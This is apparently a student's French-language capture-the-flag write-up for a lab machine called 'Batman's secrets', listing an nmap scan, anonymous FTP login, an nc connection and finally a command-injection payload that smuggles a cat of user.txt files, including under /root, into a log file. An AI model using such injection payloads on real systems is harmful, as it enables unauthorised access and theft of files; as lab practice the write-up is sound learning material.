# <Batman's secrets>

## Techniques used
Tout dabord j'ai effectué un nmap 
```bash 
nmap <adrr> -p- -sV
```
pour scanner les différents port ouvert, ensuite j'ai constaté qu'il y avait 3 port ouvert. Le port 21 déstiné à du transfert de fichier via connexion au server ftp et le port 22 pour de la connexion ssh et un port tcp.

À ce moment là j'ai essayé de me connecté aux 3 serveurs avec des mots de passe par defaut comme admin password etc mais cela était en vin. J'ai ensuité cherché sur internet et vu que par defaut on peut se connecter à un serveur ftp en anonymes et ça à marché. J'ai ensuite observé que il y avait un fichier alert.py j'ai vu une possiblité de reverse shell qui ne marchait pas j'ai simpelement cat le fichier user.txt dans le report.txt

----- 

## Tools used
J'ai utilisé nmap pour le scan des port et ftp pour me connecter au serveur ftp enfin ssh.

-----

## Commands typed and their output
<!-- Les commandes exécutées et leurs sorties exactes -->

### Commande 1 : <Description brève>
```bash
nmap <addr> -sV -p i-n
```
Cette commande permet de scanner les ports ouverts sur une machine d'interval i jusqu'à n.

### Commande 2 : <Description brève>
```bash
ftp <addr> -p <port>
```
Cette commande permet de se connecter au serveur ftp.

### Commande 3 : <Description brève>
```bash
nc <addr> <port>
```
Cette commande permet de se connecter au serveur tcp.


### Commande 4 : <Injection>
```bash
'; cat /home/*/user.txt /root/user.txt 2>/dev/null > /opt/hotline/logs/report.txt; #
```
Cette commande permet de chercher le fichier user.txt et de le rediriger dans le report.txt tout en ignorant les erreur

